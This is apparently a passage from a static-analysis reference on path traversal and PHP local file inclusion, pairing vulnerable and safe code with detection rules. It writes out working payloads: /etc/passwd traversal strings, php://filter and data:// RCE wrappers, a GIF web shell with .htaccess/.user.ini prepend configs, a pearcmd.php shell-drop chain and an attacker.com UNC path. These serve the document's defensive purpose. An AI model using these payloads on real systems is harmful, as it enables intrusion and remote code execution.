- Direct stream calls `new FileInputStream(fileName)` / `new FileOutputStream(fileName)` are **VULN** when `fileName` is tainted.
- Only `getCanonicalPath()` + `startsWith` check makes it **SAFE**.
- If a helper overwrites tainted data with a fixed literal before the sink → **SAFE**.

## PHP-Specific LFI Bypass Patterns

### Null Byte Truncation (PHP < 5.3.4)

```php
// VULNERABLE: extension appended but null byte truncates in older PHP
include($_GET['page'] . '.php');
// Attacker: page=../../../../etc/passwd%00
// Result in PHP < 5.3.4: include('../../../../etc/passwd')  (.php truncated at null byte)

// VULN indicator: PHP version < 5.3.4 AND include/require with appended extension AND user input
// Modern PHP (>= 5.3.4): null byte throws a ValueError — not exploitable this way
```

### str_replace('../') Bypass Patterns

```php
// VULNERABLE: simple string replacement is bypassable
$page = str_replace('../', '', $_GET['page']);
include('pages/' . $page . '.php');
// Bypass: ....// → after removing ../ → ../
// Bypass: ..%2F → URL-decoded after sanitization by web server
// Bypass: ..\ (Windows backslash)

// VULNERABLE: only sanitizing forward slash traversal
$page = str_replace('../', '', $_GET['page']);
// Bypasses on Windows: ..\, ..\ URL-encoded as %2e%2e%5c

// SAFE: use realpath() + startsWith check
$safePath = realpath('pages/' . $_GET['page'] . '.php');
if ($safePath === false || strpos($safePath, realpath('pages/')) !== 0) {
    die('Access denied');
}
```

### PHP Wrapper LFI

```php
// VULNERABLE: include/require/file_get_contents accepting PHP wrappers
include($_GET['page']);
// Attacker: php://filter/convert.base64-encode/resource=config.php  → reads source code
// Attacker: data://text/plain;base64,PD9waHAgc3lzdGVtKCdpZCcpOz8+  → RCE (allow_url_include=On)
// Attacker: zip://uploads/evil.zip#shell.php  → executes uploaded PHP in ZIP

// VULN condition for RCE via wrapper:
// - allow_url_include=On: enables data://, http://, ftp:// inclusion
// - allow_url_fopen=On: enables remote URLs in file_get_contents

// Detection: any include/require with user input = LFI at minimum; check php.ini for allow_url_include
```

### php://filter convert.iconv Filter-Chain RCE (no upload, no log, no writable dir)

**The single most important severity driver for an `include()`/`require()` LFI sink.** `php://filter` is a stream filter applied to a **local** resource — it is **not** a URL include — so it is gated by **neither** `allow_url_include` **nor** `allow_url_fopen`. By chaining many `convert.iconv.<enc1>.<enc2>` steps together with `convert.base64-decode`, an attacker makes the *wrapper string itself* materialize arbitrary executable PHP bytes, which `include`/`require` then runs. No file upload, no readable/poisonable log, no writable directory, and no remote-URL settings are required. Public chain generators emit the full filter string from a target PHP payload.

```php
// VULNERABLE — include() sink reachable with a php://filter chain
include($_GET['page']);                 // or include('templates/' . $_GET['tpl'] . '.php')
// Attacker (one long generated string), shape:
//   page=php://filter/convert.iconv.UTF8.CSISO2022KR|convert.base64-decode|...|resource=php://temp
// -> the chain emits `<?php system($_GET["c"]); ?>` which include() executes -> RCE
// Works even when: allow_url_include=Off, allow_url_fopen=Off, no upload, no readable logs,
//                  web root not writable, and the sink appends ".php" (the filter operates on the stream).
```

**Severity rule (raises the ceiling):** when the sink is **`include`/`require`/`include_once`/`require_once`** (code execution) AND a `php://` wrapper is reachable (not stripped by an allowlist/`basename`/scheme filter), treat the finding as **Critical (RCE)** by default — the filter-chain completes with none of the classic preconditions. Only a **read-only** sink (`readfile`/`file_get_contents`/`fopen`/`file`/`fpassthru`) without an include caps the ceiling at source/secret disclosure. Do **not** downgrade an include-sink LFI to "Medium, read-only" merely because there is no upload, no log access, and `allow_url_include=Off`.

**Grep seeds**: `php://filter` adjacent to `include(`/`require(`; `convert.iconv`; `convert.base64-decode`; long `php://filter/...|...|resource=` strings in tests/logs.

### php://filter as a *blind* file-read oracle (no output sink required)

Distinct from the two cases above (filter-chain-**RCE** into an `include` sink, and base64 **source disclosure** from a readable sink): a `file_get_contents`/`fopen`/image-decoder sink whose **only observable is success vs error** (HTTP 200 vs 500, or a timing/size difference) can still be turned into a **full file read** with a `php://filter` chain used as an **error oracle**. The chain amplifies the target so that specific leading bytes trip a memory/processing failure while others pass: e.g. `php://filter/convert.base64-encode|dechunk/resource=/target` — the `dechunk` filter deletes a single line that begins with a hex digit (`0-9a-fA-F`) but passes any other line unchanged, and repeated `convert.iconv.<enc>.<enc>` steps (e.g. `latin1.UTF-32`) **blow the string up 4× per pass** until a non-hex leading byte exhausts memory → **500**. Each request leaks one base64 character by whether it errors, reconstructing the file byte-by-byte through a boolean/error oracle with **no file content ever returned**. This means a sink that merely *accepts a URL/path* and *reports success/failure* (a common shape: a "fetch image from URL" / avatar-from-URL feature, an import that validates a file) is a full arbitrary-file-read primitive, not merely blind SSRF.
- **VULN shape**: user input reaches `file_get_contents($url)`/`fopen`/an image-library constructor that accepts URLs (`Intervention` `ImageManager->make($url)`, `Image::make`, GD/Imagick from a path) — these happily accept `file://`, `php://filter`, `data://` wrappers, so "it's just an image URL" is LFI + oracle, not only SSRF. A `FILTER_VALIDATE_URL` check does **not** block `php://filter`/`file://`.
- **SAST signals**: `file_get_contents`/`fopen`/`ImageManager(->|::)make`/`Image::make` on a value that is a user-supplied URL/path with no scheme allowlist; a fetch/import/preview whose response distinguishes success from error on attacker-controlled paths; `php://filter/...|dechunk` or stacked `convert.iconv` in payloads/logs.
- **SAFE**: pass only a **server-written temp-file path** (never a user URL/string) into image libraries; allowlist schemes to `https?:` (reject `php://`/`file://`/`data://`) *before* the sink; don't expose per-byte success/error differences on file operations.

### .user.ini / .htaccess auto_prepend_file → RCE

When an upload (or any attacker-controlled file write) can land a file in or beside a directory where PHP executes, a dropped config file forces the server to auto-include attacker PHP on **every** request to that directory — RCE without needing any LFI parameter once it lands. `auto_prepend_file` (and `auto_append_file`) is honored from `.user.ini` on PHP-FPM/CGI and from `.htaccess` on Apache + mod_php.

The same **file-write → config-that-executes** shape recurs beyond PHP, in config formats whose own syntax can run commands at parse/reload time: a write to a **uWSGI `.ini`** — whose `@(exec://<cmd>)` / `@(call://…)` "magic" operators execute during config parsing — paired with `py-auto-reload`/touch-reload re-reads it and gives RCE on the next reload (a polyglot payload, e.g. a valid PDF that is also a valid uWSGI `.ini`, lets an innocuous-looking upload double as the config). Likewise a write to a shell/CI config auto-sourced on the next run, a `.git/hooks/*`, or a `Makefile`/task file a job later invokes. **Signal**: an attacker-controlled write whose destination is (or can traverse to) a config/hook/init file a runtime re-reads, especially one supporting embedded command/exec directives; treat "write path + auto-reload/auto-include" as an RCE chain, not a mere file write.

```ini
; .user.ini (PHP-FPM/CGI) — auto-includes the polyglot shell on every .php hit in this dir
auto_prepend_file=shell.gif
```
```apache
# .htaccess (Apache + mod_php) — treat .gif as PHP, or force auto-prepend
AddType application/x-httpd-php .gif
php_value auto_prepend_file shell.gif
```
```php
# shell.gif — image magic bytes pass content checks; PHP runs on include
GIF89a<?php system($_GET['c']); ?>
```

**SAST angle**: an upload feature that does not pin the destination filename/extension to a server-side allowlist (lets `.user.ini`/`.htaccess`/`.gif`-as-PHP land in a PHP-served dir) is an **RCE** path, not merely "unrestricted upload" — cross-reference `arbitrary_file_upload.md`. **Grep seeds**: `auto_prepend_file`, `auto_append_file`, `.user.ini`, `.htaccess`, `AddType`, `php_value`, `application/x-httpd-php`.

### PHP Session File Inclusion

Session files live at `{session.save_path}/sess_{PHPSESSID}` (default often `/var/lib/php/sessions/` or `/var/lib/php*/sessions/` in container images). PHP serializes `$_SESSION` values into the file; if attacker-controlled bytes reach session storage and the file is later `include`d, the payload executes.

```php
// VULNERABLE: include session file keyed to victim or attacker PHPSESSID
$sessionFile = ini_get('session.save_path') . '/sess_' . $_COOKIE['PHPSESSID'];
include($sessionFile);

// VULNERABLE: include session file with user-controlled session ID
$sessionFile = '/var/lib/php/sessions/sess_' . $_GET['sessid'];
include($sessionFile);

// VULNERABLE: reflected/stored field written to session, then session file included
$_SESSION['theme'] = $_GET['color'];  // or $_POST, reflected in response elsewhere
include('/var/lib/php/sessions/sess_' . session_id());  // include own session file
// Attacker sets PHPSESSID cookie, submits <?php ... ?> in color=, triggers include
```

**Grep seeds**: `sess_`, `session.save_path`, `PHPSESSID`, `$_SESSION[` adjacent to `include(`/`require(`

### LFI → RCE via pearcmd.php (Docker PHP images)

Official PHP Docker images often ship `/usr/local/lib/php/pearcmd.php`. When user input reaches `include`/`require`/`file_get_contents`/`fopen` as a path (params such as `file`, `page`, `include`) and extra query arguments propagate, `pearcmd.php` may interpret the query string as CLI argv when `register_argc_argv=On` (common in dev images).

**Chain**: include `/usr/local/lib/php/pearcmd.php` with `+config-create` argv → writes attacker-controlled PHP to a web-readable path → follow-up include or direct HTTP fetch of dropped file → RCE.

```php
// VULNERABLE — path param reaches include; query args become pearcmd argv
include('/' . ltrim($_GET['file'], '/'));
// Attacker: file=usr/local/lib/php/pearcmd.php&+config-create+/&/<?=system($_GET['c']);?>+/var/www/html/s.php
```

**Grep seeds**: `pearcmd`, `/usr/local/lib/php/pearcmd`, `+config-create`, `register_argc_argv`

### Common Include Targets (Analyst Enumeration)

When dynamic `include($_GET[...])` / `require` exists without allowlist, enumerate beyond `/etc/passwd`:

```text
/var/lib/php/sessions/sess_<PHPSESSID>   # session.save_path default
/var/lib/php*/sess_*                     # version-specific session dirs
/var/mail/<user>                         # local mail spool
/var/spool/mail/<user>                   # alternate mail spool layout
/proc/self/environ
/tmp/php*                                # upload temp names
/usr/local/lib/php/pearcmd.php           # Docker PHP + register_argc_argv
```

Mail spool paths are relevant when cron, `mail()`, or MTA output lands in mbox files that later become inclusion targets.

## IIS-Specific Path Traversal Patterns

### Tilde Shortname Enumeration

```
// NOT a code pattern — IIS server behavior
// IIS generates 8.3 short names for files/dirs
// Attacker can enumerate filenames via: GET /a~1/b~1/secret.txt HTTP/1.1
// This is an IIS server configuration issue, not an app code issue
// DETECTION: Only relevant if code passes user-controlled path to IIS file system ops
```

### Unicode / Double-Decode in ASP.NET

```csharp
// VULNERABLE: Path constructed from URL without proper decoding
string filePath = Server.MapPath(Request.QueryString["file"]);
// Attacker: file=..%252fetc%252fpasswd → double-decoded → ../../etc/passwd
// %25 → % then %2f → / = ../ after double decode

// VULNERABLE: Path.Combine with absolute path injection
string filePath = Path.Combine(baseDir, Request.QueryString["file"]);
// If "file" = "C:\Windows\win.ini" (absolute path), Path.Combine returns the absolute path
// Effectively ignoring baseDir

// SAFE:
string userFile = Request.QueryString["file"];
string combined = Path.GetFullPath(Path.Combine(baseDir, userFile));
if (!combined.StartsWith(baseDir)) throw new Exception("Path traversal detected");
```

### ASP / ASPX Double Extension

```csharp
// VULNERABLE: path allows ../ to reach web.config or App_Code
string template = Path.Combine(templateDir, Request.QueryString["template"] + ".html");
// template=../../../../web.config%00 (null byte bypass in some .NET versions)
// template=../App_Code/BusinessLogic.cs → source disclosure
```

## Windows-Specific Path Traversal Conditions

```java
// VULNERABLE: Windows UNC path injection
String path = baseDir + request.getParameter("file");
File f = new File(path);
// Attacker: file=\\attacker.com\share\secret → UNC path reaches remote share
// VULN on Windows servers where UNC paths are followed

// VULNERABLE: Windows device name injection
// CON, PRN, AUX, NUL, COM1-COM9, LPT1-LPT9 as filename components → DoS or unexpected behavior
String filename = request.getParameter("filename");
new File(baseDir, filename);
// filename="NUL" → hangs; filename="CON" → reads from console

// VULNERABLE: Alternate Data Streams (Windows NTFS)
// file=secret.txt::$DATA → reads the main stream
// file=legit.txt:evil.php → ADS execution in some IIS configs
```

## Additional Java Path Traversal Sink Patterns

```java
// VULNERABLE: ClassLoader.getResourceAsStream with user input
getClass().getResourceAsStream(request.getParameter("resource"));
// Can read classpath resources including application.properties, config files

// VULNERABLE: ZipFile entry path not validated
ZipFile zip = new ZipFile(uploadedFile);
for (ZipEntry entry : Collections.list(zip.entries())) {
    File dest = new File(extractDir, entry.getName());
    // entry.getName() = "../../webapps/ROOT/shell.jsp" → Zip Slip
}

// VULNERABLE: Filename from Content-Disposition header
String contentDisposition = request.getHeader("Content-Disposition");
String filename = contentDisposition.split("filename=")[1];  // user-controlled
new File(UPLOAD_DIR, filename);  // path traversal if filename = "../config/db.properties"

// SAFE: always canonicalize and verify prefix
String filename = Paths.get(userInput).getFileName().toString();  // strips directory components
File dest = new File(baseDir, filename).getCanonicalFile();
if (!dest.getPath().startsWith(baseDir)) throw new SecurityException();
```

## PHP/Java TRUE POSITIVE Detection Summary

- `include/require($_GET['page'])` with no realpath validation → **CONFIRM** (LFI, RCE with wrappers)
- `str_replace('../', '', input)` used as traversal protection → **CONFIRM** (bypassable with `....//`)
- `new File(baseDir, userInput)` without `getCanonicalFile().startsWith(baseDir)` check → **CONFIRM**
- `ZipEntry.getName()` used directly in file path construction → **CONFIRM** (Zip Slip)
- `Path.Combine(baseDir, userInput)` without `GetFullPath` + startsWith check → **CONFIRM** (.NET)
- `ClassLoader.getResourceAsStream(userInput)` → **CONFIRM** (classpath file disclosure)
- In benchmark mode, use project tag `path_traversal` for vulhub representative dirs even when the primitive is local file inclusion or path traversal.
- FALSE POSITIVE guard: do not keep `path_traversal_lfi_rfi` as the reported tag for `vulhub`.

## Sources, Sinks & Sanitizers

Path traversal is modeled as **taint from remote sources to path-creation / file-access sinks**, with language-specific sanitizers (canonical path + prefix check, filename-only validation).

**Sources**: HTTP parameters, cookies, headers, request bodies (`ActiveThreatModelSource` / `RemoteFlowSource`).

**Sinks**: `fs.readFile`, `path.join` → file open, `sendFile`, Java `new File(…)`, `Paths.get`, Python `open`/`os.path.join`, Go `filepath.Join` + `os.Open`, archive `extract` entry paths.

**Sanitizers (Java `PathInjectionSanitizer`)**: `getCanonicalPath()` + trusted prefix guard; `Path.normalize()` + prefix; rejection of `..` and separators; exact path match guards; Kotlin `FilesKt`/`StringsKt` prefix checks paired with traversal guards.

**Sanitizers (JS `TaintedPath`)**: `path.resolve`/`realpathSync` + root prefix check; `sanitize-filename`; allowlist regex on basename; barrier guards on normalized absolute paths within root.

**SAFE patterns**: `File(base, tainted).getCanonicalFile()` then `startsWith(safeRoot)`; Python `realpath` + prefix; deny absolute paths; validate `ZipEntry.getName()` before extract.

Commonly affected languages: JavaScript, Java, Python, Go, C#, Ruby, Rust, Swift.

**Manual triage**: PHP `include`/`require` LFI (sink is code execution, not path label). RFI via `allow_url_include` is not modeled as a dedicated query.
